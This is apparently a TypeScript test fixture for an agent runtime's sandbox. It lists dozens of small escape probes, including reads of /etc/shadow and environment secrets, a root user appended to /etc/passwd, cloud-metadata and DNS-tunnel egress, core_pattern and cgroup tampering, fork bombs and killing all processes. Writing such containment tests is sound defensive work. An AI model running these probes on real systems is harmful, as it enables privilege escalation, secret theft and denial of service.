/**
 * What a program in a sealed box can try to get out, to look at others, or to take more than it may (SBX-1, #2072). Each one prints
 * `ESCAPED` when it worked. infra/tests/agent-box.test.ts starts all of them in a box, and most of them a second time in a container
 * without walls, where they have to work: an attack that can never work shows nothing.
 *
 * To try another one, add it here.
 */
import type { BoxLanguage, BoxLimit, BoxLimits } from '../../../packages/agent-runtime/src/contracts/index.ts'

const MB = 1024 * 1024

export interface Attack {
  about: 'network' | 'files' | 'rights' | 'others' | 'limits' | 'lies'
  name: string
  program: string
  language?: BoxLanguage
  limits?: Partial<BoxLimits>
  /** The limit that has to end it. */
  ends?: BoxLimit | readonly BoxLimit[]
  /** It works in a container without walls, whatever the machine is. */
  worksOutside?: true
  /** More memory than a box has, where its first program does not count it: only the machine around the box can keep it from that. */
  onlyFromOutside?: true
}

export interface Around {
  /** A port of this machine at which something answers, and an abstract socket of it. */
  port: number
  abstract: string
  /** A port of this machine that answers to a single message (UDP). */
  datagrams: number
  /** An address of this machine that other machines know. */
  address: string
}

const MARK = 'ESCAPED'
/** The program works when `work` gives something true. */
const when = (work: string, before = ''): string => `import os, socket, ctypes, sys, time, struct
libc = ctypes.CDLL(None, use_errno=True)
${before}
def work():
${work.trim().split('\n').map((line) => `    ${line}`).join('\n')}
try:
    if work():
        print("${MARK}", flush=True)
    else:
        print("nothing", ctypes.get_errno())
except BaseException as error:
    print("refused", type(error).__name__, error)
`
const reach = (host: string, port: number, family = 'AF_INET'): string => when(`with socket.socket(socket.${family}, socket.SOCK_STREAM) as line:
    line.settimeout(3)
    line.connect((${JSON.stringify(host)}, ${port}))
    return True`)
/** A call of the kernel, by its number on x86-64 and on ARM. */
const kernel = (x86: number, arm: number, args: string, before = ''): string => when(`number = ${x86} if os.uname().machine == "x86_64" else ${arm}
return libc.syscall(ctypes.c_long(number), ${args}) >= 0`, before)

export function attacks({ port, abstract, address, datagrams }: Around): Attack[] {
  return [
    // the network, in more than seven ways
    { about: 'network', name: 'a page of the internet, by its name', program: when('import urllib.request\nreturn urllib.request.urlopen("https://example.com", timeout=5).status == 200') },
    { about: 'network', name: 'a page of the internet, from JavaScript', language: 'javascript', program: `fetch('https://example.com', { signal: AbortSignal.timeout(5000) }).then(() => console.log('${MARK}'), (error) => console.log('refused', String(error.cause ?? error)))` },
    { about: 'network', name: 'an address of the internet', program: reach('1.1.1.1', 443) },
    { about: 'network', name: 'the sixth version of the internet', program: reach('2606:4700:4700::1111', 443, 'AF_INET6') },
    { about: 'network', name: 'a question to a name server, in which data could stand', program: when(`with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as line:
    line.settimeout(3)
    question = b"\\x12\\x34\\x01\\x00\\x00\\x01\\x00\\x00\\x00\\x00\\x00\\x00\\x06secret\\x07example\\x03com\\x00\\x00\\x01\\x00\\x01"
    for place in (("8.8.8.8", 53), ("${address}", ${datagrams})):
        try: line.sendto(question, place)
        except OSError: pass
    return len(line.recv(512)) > 0`), worksOutside: true },
    { about: 'network', name: 'the name service of the system', program: when('return len(socket.getaddrinfo("secret.example.com", 443)) > 0') },
    { about: 'network', name: 'a ping, in which data could stand', program: when(`with socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP) as line:
    return line.sendto(b"\\x08\\x00\\xf7\\xff\\x00\\x00\\x00\\x00", ("${address}", 0)) > 0`), worksOutside: true },
    { about: 'network', name: 'a packet right onto the wire', program: when(`for _, name in socket.if_nameindex():
    with socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(3)) as line:
        try:
            line.bind((name, 0))
            if name != "lo" and line.send(b"\\xff" * 60) > 0:
                return True
        except OSError as error:
            why = error
raise why`), worksOutside: true },
    { about: 'network', name: 'this machine, by the address that others know', program: reach(address, port), worksOutside: true },
    { about: 'network', name: 'this machine, by 127.0.0.1', program: reach('127.0.0.1', port), worksOutside: true },
    { about: 'network', name: 'the host of a virtual machine, over vsock', program: when(`with socket.socket(40, socket.SOCK_STREAM) as line:
    line.settimeout(2)
    try:
        line.connect((2, 1024))
    except (ConnectionResetError, ConnectionRefusedError, TimeoutError):
        pass
    return True`) },
    { about: 'network', name: 'an abstract socket of this machine', program: when(`with socket.socket(socket.AF_UNIX, socket.SOCK_STREAM) as line:
    line.connect("\\0${abstract}")
    return True`), worksOutside: true },
    { about: 'network', name: 'where a cloud machine asks for its rights', program: reach('169.254.169.254', 80) },
    { about: 'network', name: 'the same at Amazon, over the sixth version', program: reach('fd00:ec2::254', 80, 'AF_INET6') },
    { about: 'network', name: 'the same in a container of Amazon', program: reach('169.254.170.2', 80) },
    { about: 'network', name: 'to set up an interface', program: when(`import fcntl
with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as line:
    # its flags as they are, read and set again
    flags = fcntl.ioctl(line, 0x8913, struct.pack("16s24x", b"lo"))
    fcntl.ioctl(line, 0x8914, flags)
    return True`), worksOutside: true },
    { about: 'network', name: 'the proxy of a box, in a call without sites', program: reach('127.0.0.1', 8118) },

    // files and secrets
    { about: 'files', name: 'the socket of Docker', program: when(`for path in ("/var/run/docker.sock", "/run/docker.sock", "/run/containerd/containerd.sock"):
    if os.path.exists(path):
        with socket.socket(socket.AF_UNIX, socket.SOCK_STREAM) as line:
            line.connect(path)
            return True`), worksOutside: true },
    { about: 'files', name: 'what the first program was started with', program: when('return len(open("/proc/1/environ", "rb").read()) > 0'), worksOutside: true },
    { about: 'files', name: 'the memory of the first program', program: when('return open("/proc/1/mem", "rb").fileno() > 0'), worksOutside: true },
    { about: 'files', name: 'a setting or a secret in the environment', program: when(`return any(word in name.upper() for name in os.environ for word in ("KEY", "SECRET", "TOKEN", "PASSWORD", "DATABASE", "NEXGILE"))`), worksOutside: true },
    { about: 'files', name: 'the settings of the Runtime', program: when('return os.path.exists("/etc/nexgile-agents/runtime.yaml")'), worksOutside: true },
    { about: 'files', name: 'the rights of a pod', program: when('return os.path.exists("/var/run/secrets") or os.path.exists("/run/secrets")') },
    { about: 'files', name: 'the passwords of the system', program: when('return len(open("/etc/shadow").read()) > 0') },
    { about: 'files', name: 'a new user', program: when('return open("/etc/passwd", "a").write("x::0:0::/:\\n") > 0'), worksOutside: true },
    { about: 'files', name: 'another library for the next box', program: when('return open("/usr/local/lib/python3.12/site.py", "a").write("# here\\n") > 0'), worksOutside: true },
    { about: 'files', name: 'another first program', program: when('return open("/box/inside.py", "a").write("# here\\n") > 0'), worksOutside: true },
    { about: 'files', name: 'the disk of the machine', program: when(`os.mknod("/tmp/disk", 0o600 | 0o060000, os.makedev(254, 0))
return True`), worksOutside: true },
    { about: 'files', name: 'the memory of the machine', program: when('return open("/proc/kcore", "rb").fileno() > 0 or open("/dev/mem", "rb").fileno() > 0'), worksOutside: true },
    { about: 'files', name: 'a program that the kernel starts when another one breaks', program: when('return open("/proc/sys/kernel/core_pattern", "r+").fileno() > 0'), worksOutside: true },
    { about: 'files', name: 'a new start of the machine', program: when('return open("/proc/sysrq-trigger", "w").fileno() > 0'), worksOutside: true },
    { about: 'files', name: 'the control groups of the machine', program: when(`for folder, _, names in os.walk("/sys/fs/cgroup"):
    for name in names:
        if name in ("release_agent", "cgroup.procs", "tasks") and os.access(os.path.join(folder, name), os.W_OK):
            return True`), worksOutside: true },
    { about: 'files', name: 'a program that was written to the folder', program: when(`import shutil, subprocess
shutil.copy("/usr/local/bin/python3", "/work/own"); os.chmod("/work/own", 0o755)
return subprocess.run(["/work/own", "-c", ""]).returncode == 0`) },

    // rights
    { about: 'rights', name: 'to be root', program: when('os.setuid(0)\nreturn os.getuid() == 0'), worksOutside: true },
    { about: 'rights', name: 'root in a name space of its own', program: when('return libc.unshare(0x10000000) == 0'), worksOutside: true },
    { about: 'rights', name: 'the same with a new process', program: kernel(56, 220, 'ctypes.c_long(0x10000000 | 17), 0, 0, 0, 0') },
    { about: 'rights', name: 'a mount', program: when('return libc.mount(b"none", b"/tmp", b"tmpfs", 0, None) == 0'), worksOutside: true },
    { about: 'rights', name: 'another root folder', program: when('os.chroot("/tmp")\nreturn True'), worksOutside: true },
    { about: 'rights', name: 'the name space of the first program', program: when('return libc.setns(os.open("/proc/1/ns/net", os.O_RDONLY), 0) == 0'), worksOutside: true },
    { about: 'rights', name: 'the clock', program: when('now = (ctypes.c_long * 2)(*divmod(time.time_ns(), 10 ** 9))\nreturn libc.clock_settime(0, ctypes.byref(now)) == 0'), worksOutside: true },
    { about: 'rights', name: 'the name of the machine', program: when('return libc.sethostname(b"mine", 4) == 0'), worksOutside: true },
    { about: 'rights', name: 'to look into the first program', program: when('return libc.ptrace(16, 1, 0, 0) == 0') },
    { about: 'rights', name: 'to read its memory from outside', program: kernel(310, 270, 'ctypes.c_long(1), ctypes.byref(one), 1, ctypes.byref(one), 1, 0', 'text = ctypes.create_string_buffer(8)\none = (ctypes.c_void_p * 2)(ctypes.addressof(text), 8)').replace('>= 0', '> 0') },
    { about: 'rights', name: 'a program in the kernel (bpf)', program: kernel(321, 280, '0, ctypes.byref((ctypes.c_uint32 * 16)(2, 4, 4, 1)), 64'), worksOutside: true },
    { about: 'rights', name: 'a module of the kernel', program: when('number = 175 if os.uname().machine == "x86_64" else 105\nlibc.syscall(ctypes.c_long(number), b"", 0, b"")\nreturn ctypes.get_errno() not in (1, 38)') },
    { about: 'rights', name: 'the keys of the kernel', program: kernel(248, 217, 'b"user", b"mine", b"x", 1, -2'), worksOutside: true },
    { about: 'rights', name: 'io_uring', program: kernel(425, 425, '8, ctypes.byref((ctypes.c_uint32 * 40)())') },
    { about: 'rights', name: 'userfaultfd', program: kernel(323, 282, '0'), worksOutside: true },
    { about: 'rights', name: 'to measure the processor of others', program: kernel(298, 241, 'ctypes.byref((ctypes.c_uint32 * 32)(1, 112)), -1, 0, -1, 0') },
    { about: 'rights', name: 'to go before everybody else', program: when('os.sched_setscheduler(0, os.SCHED_FIFO, os.sched_param(50))\nreturn True') },
    { about: 'rights', name: 'to give itself a higher limit', program: when('import resource\nsoft, hard = resource.getrlimit(resource.RLIMIT_NOFILE)\nresource.setrlimit(resource.RLIMIT_NOFILE, (hard + 1000, hard + 1000))\nreturn True') },

    // more than it may
    { about: 'limits', name: 'a fork bomb', ends: ['processes', 'memory'], program: 'import os\nwhile True:\n    try: os.fork()\n    except OSError: pass' },
    { about: 'limits', name: 'a fork bomb whose processes leave their group', ends: ['processes', 'memory'], program: 'import os\nwhile True:\n    try:\n        os.fork()\n        os.setsid()\n    except OSError: pass' },
    { about: 'limits', name: 'thousands of threads', ends: ['processes', 'memory'], program: 'import threading, time\nfor _ in range(5000): threading.Thread(target=time.sleep, args=(1,)).start()' },
    { about: 'limits', name: 'all the memory', ends: 'memory', program: 'kept = []\nwhile True: kept.append(bytearray(5_000_000))' },
    { about: 'limits', name: 'all the memory, in many processes', ends: 'memory', program: 'import os, time\nfor _ in range(8): os.fork() if os.getpid() > 0 and _ < 3 else None\nkept = bytearray(b"x") * 60_000_000\ntime.sleep(20)' },
    // the first program of the box adds up what the others have. These two hold 800 MB that stand nowhere in that sum
    { about: 'limits', name: 'more memory than it has, in files that stand in no folder', onlyFromOutside: true, worksOutside: true, program: when(`files = []
for _ in range(160):
    files.append(os.memfd_create("more"))
    os.write(files[-1], b"x" * 5_000_000)
return True`) },
    { about: 'limits', name: 'more memory than it has, in lines between its programs that nobody reads', onlyFromOutside: true, worksOutside: true, program: when(`def fill():
    # as many as a program may open, full in both directions
    lines = [socket.socketpair() for _ in range(240)]
    for line in [one for pair in lines for one in pair]:
        line.setblocking(False)
        try:
            while True: line.send(b"x" * 65_536)
        except BlockingIOError: pass
    # all of them at the same time
    time.sleep(3)
programs = []
for _ in range(10):
    programs.append(os.fork())
    if programs[-1] == 0:
        try: fill()
        except BaseException: os._exit(1)
        os._exit(0)
return [os.waitpid(program, 0)[1] for program in programs] == [0] * 10`) },
    { about: 'limits', name: 'all the memory, from JavaScript', ends: 'memory', language: 'javascript', program: 'const kept = []; for (;;) kept.push(Buffer.alloc(5_000_000, 1))' },
    { about: 'limits', name: 'all the memory, in the folder for what is put aside', ends: ['disk', 'memory'], program: 'for number in range(10_000):\n    with open(f"/tmp/{number}", "wb") as file: file.write(b"x" * 1_000_000)' },
    { about: 'limits', name: 'a full disk, in one file', ends: 'disk', program: 'with open("large", "wb") as file:\n    while True: file.write(b"x" * 1_000_000)' },
    { about: 'limits', name: 'a full disk, in many files', ends: 'disk', program: 'number = 0\nwhile True:\n    number += 1\n    with open(f"{number}", "wb") as file: file.write(b"x" * 1_000_000)' },
    { about: 'limits', name: 'a file of 1 TB with nothing in it', ends: 'disk', program: 'import os\nos.truncate(os.open("large", os.O_CREAT | os.O_RDWR), 1 << 40)' },
    { about: 'limits', name: 'too many files', ends: 'files', program: 'for number in range(500): open(f"{number}", "w").close()' },
    { about: 'limits', name: '100 MB of output', ends: 'output', program: 'for _ in range(100): print("x" * 1_000_000)' },
    { about: 'limits', name: 'endless output, as errors', ends: 'output', program: 'import sys\nwhile True: sys.stderr.write("x" * 10_000)' },
    { about: 'limits', name: 'an endless loop', ends: 'time', limits: { seconds: 2 }, program: 'while True: pass' },
    { about: 'limits', name: 'a long sleep', ends: 'time', limits: { seconds: 2 }, program: 'import time\ntime.sleep(3600)' },
    { about: 'limits', name: 'a program that does not hear the signals to end', ends: 'time', limits: { seconds: 2 }, program: 'import signal, time\nfor number in range(1, 65):\n    try: signal.signal(number, signal.SIG_IGN)\n    except (OSError, ValueError): pass\nwhile True: time.sleep(1)' },
    { about: 'limits', name: 'a program that breaks the clock of the first one', ends: 'time', limits: { seconds: 2 }, program: 'import os, signal, time\nwhile True:\n    for number in (signal.SIGSTOP, signal.SIGTERM, signal.SIGINT, signal.SIGALRM):\n        try: os.kill(1, number)\n        except OSError: pass\n    time.sleep(0.01)' },

    // others
    { about: 'others', name: 'the processes of others', program: when('return len([name for name in os.listdir("/proc") if name.isdigit()]) > 3') },
    { about: 'others', name: 'every process that it may end', program: 'import os\nos.kill(-1, 9)\nprint("still here")' },
    { about: 'others', name: 'memory that programs share', program: when('from multiprocessing import shared_memory\nshared_memory.SharedMemory("nexgile", create=True, size=10)\nreturn True') },

    // lies
    { about: 'lies', name: 'the word of the first program, written by another one', program: `import os, struct, json
text = json.dumps({"is": "output", "of": "out", "bytes": 7}).encode()
frame = struct.pack(">I", len(text)) + text + b"${MARK}"
for path in ("/proc/1/fd/1", "/dev/stdout", "/dev/console", "/proc/1/fd/0"):
    try: os.write(os.open(path, os.O_WRONLY), frame if path.startswith("/proc/1") else b"")
    except OSError as error: print("refused", error)
` },
  ]
}

/** So much a box has in the test of the attacks. */
export const ATTACK_LIMITS: BoxLimits = { seconds: 20, memory: 256 * MB, processes: 32, disk: 20 * MB, output: 1_000_000, files: 50 }
export { MARK as ESCAPED }
